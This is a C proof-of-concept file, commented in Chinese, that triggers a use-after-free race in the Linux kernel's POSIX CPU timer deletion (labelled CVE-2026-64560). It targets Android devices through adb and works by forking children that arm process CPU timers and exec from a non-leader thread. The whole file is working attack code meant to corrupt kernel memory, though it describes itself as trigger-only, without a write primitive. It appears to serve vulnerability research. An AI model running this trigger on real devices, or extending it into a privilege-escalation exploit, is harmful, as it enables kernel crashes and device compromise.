/* cve_2026_64560_race.c —— CVE-2026-64560 纯触发探针 v3（不写原语、不做堆风水）
 *
 * v3 相对 v2 的两处改进（对应文档 §7 的第 1、2 条）：
 *   1) **不再猜 timer_t 编码**：直接把 `timer_create()` 返回的原始 handle
 *      以字符串形式传给 exec 后的新映像；同时在 helper 里对 handle 做
 *      `timer_gettime()` 自检，打印它是否被 exec 继承、delete 的 errno。
 *   2) **DELAY_US 参数化**：helper 在 delete 前先 sleep 指定微秒，
 *      用来对齐「旧 leader 的 sighand 已被 de_thread 清空」的时机。
 *
 * 机理（4.14，kernel/time/posix-cpu-timers.c:370）：
 *   posix_cpu_timer_del() 用缓存的 timer->it.cpu.task（旧 leader）去
 *   lock_task_sighand()；非 leader exec 触发 de_thread() 换 leader 后，
 *   旧 leader 的 sighand 为 NULL ⇒ list_del 被跳过，但对象随后被释放
 *   ⇒ 已释放节点仍挂在 signal->cpu_timers 上（UAF）。
 *
 * 用法：
 *   adb shell 'cd /data/local/tmp && ./cve_64560'
 *   adb shell 'cd /data/local/tmp && ROUNDS=200 CHILDREN=8 DELAY_US=5000 ./cve_64560'
 *   adb shell 'cd /data/local/tmp && ./cve_64560 --helper <handle> <delay_us>'
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/wait.h>

static char g_self[256];

static void burn_cpu_ms(int ms) {
    struct timespec t0, t;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &t);
        long el = (t.tv_sec - t0.tv_sec) * 1000 + (t.tv_nsec - t0.tv_nsec) / 1000000;
        if (el >= ms) break;
        __asm__ volatile("yield" ::: "memory");
    }
}

/* exec 后的新映像 */
static int helper_main(unsigned long handle, int delay_us) {
    struct sigevent sev;
    struct itimerspec probe;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;

    if (delay_us > 0) usleep((useconds_t)delay_us);

    /* --- 1) handle 自检：确认定时器是否被 exec 继承 --- */
    errno = 0;
    int got = (handle > 0x1000) ? timer_gettime((timer_t)handle, &probe) : -2;
    int get_errno = errno;

    /* --- 2) 删除（旧 leader 已死 ⇒ 期望走 sighand==NULL 分支） --- */
    errno = 0;
    int del = timer_delete((timer_t)handle);
    int del_errno = errno;

    fprintf(stderr, "[64560][helper] handle=%lu delay=%dus gettime=%d(errno=%d) delete=%d(errno=%d)\n",
            handle, delay_us, got, get_errno, del, del_errno);

    /* 若原始 handle 无效，再扫一遍两种常见编码（保守兜底） */
    if (del != 0) {
        unsigned long base = handle >> 1;
        for (unsigned long d = 1; d <= 64; d++) {
            timer_delete((timer_t)d);
            timer_delete((timer_t)(d << 1));
            if (base) { timer_delete((timer_t)(base + d)); }
        }
    }

    /* --- 3) 放大：再 arm 一个 CPU 定时器 + 烧 CPU，逼 run_posix_cpu_timers() --- */
    timer_t t = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) == 0) {
        struct itimerspec its;
        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = 1000;
        timer_settime(t, 0, &its, NULL);
    }
    burn_cpu_ms(300);
    if (t) timer_delete(t);
    return 0;
}

struct exec_arg { unsigned long handle; int delay_us; };

static void *exec_thread(void *arg) {
    struct exec_arg *a = (struct exec_arg *)arg;
    char hbuf[32], dbuf[32];
    snprintf(hbuf, sizeof(hbuf), "%lu", a->handle);
    snprintf(dbuf, sizeof(dbuf), "%d", a->delay_us);
    char *argv[] = { g_self, (char *)"--helper", hbuf, dbuf, NULL };
    char *envp[] = { NULL };
    int e=errno; execve(g_self, argv, envp); e=errno;
    fprintf(stderr,"[64560] execve failed errno=%d (%s)\n", e, strerror(e));
    _exit(111);
}

static int child_attempt(int delay_us) {
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;

    timer_t t;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) != 0) _exit(112);

    struct itimerspec its;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_nsec = 1000;         /* 1us 后到期，尽快入队 */
    its.it_interval.tv_nsec = 1000;
    timer_settime(t, 0, &its, NULL);

    pthread_t th;
    struct exec_arg a = { .handle = (unsigned long)t, .delay_us = delay_us };
    if (pthread_create(&th, NULL, exec_thread, &a) != 0) _exit(113);

    for (;;) pause();                    /* exec 会杀掉本线程组其它线程 */
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--helper") == 0) {
        unsigned long h = argc > 2 ? strtoul(argv[2], NULL, 0) : 1;
        int d = argc > 3 ? atoi(argv[3]) : 0;
        return helper_main(h, d);
    }

    ssize_t n = readlink("/proc/self/exe", g_self, sizeof(g_self) - 1);
    if (n <= 0) snprintf(g_self, sizeof(g_self), "%s", "/data/local/tmp/cve_64560");
    else g_self[n] = 0;

    int rounds   = getenv("ROUNDS")   ? atoi(getenv("ROUNDS"))   : 100;
    int children = getenv("CHILDREN") ? atoi(getenv("CHILDREN")) : 8;
    int delay_us = getenv("DELAY_US") ? atoi(getenv("DELAY_US")) : 0;

    fprintf(stderr, "[64560] self=%s rounds=%d children=%d delay_us=%d\n",
            g_self, rounds, children, delay_us);

    for (int r = 0; r < rounds; r++) {
        pid_t pids[64];
        if (children > 64) children = 64;
        for (int c = 0; c < children; c++) {
            pid_t pid = fork();
            if (pid == 0) child_attempt(delay_us);
            pids[c] = pid;
        }
        for (int c = 0; c < children; c++)
            if (pids[c] > 0) waitpid(pids[c], NULL, 0);
        if ((r % 20) == 0)
            fprintf(stderr, "[64560] round %d/%d alive\n", r, rounds);
    }
    fprintf(stderr, "[64560] done, no observable crash\n");
    return 0;
}
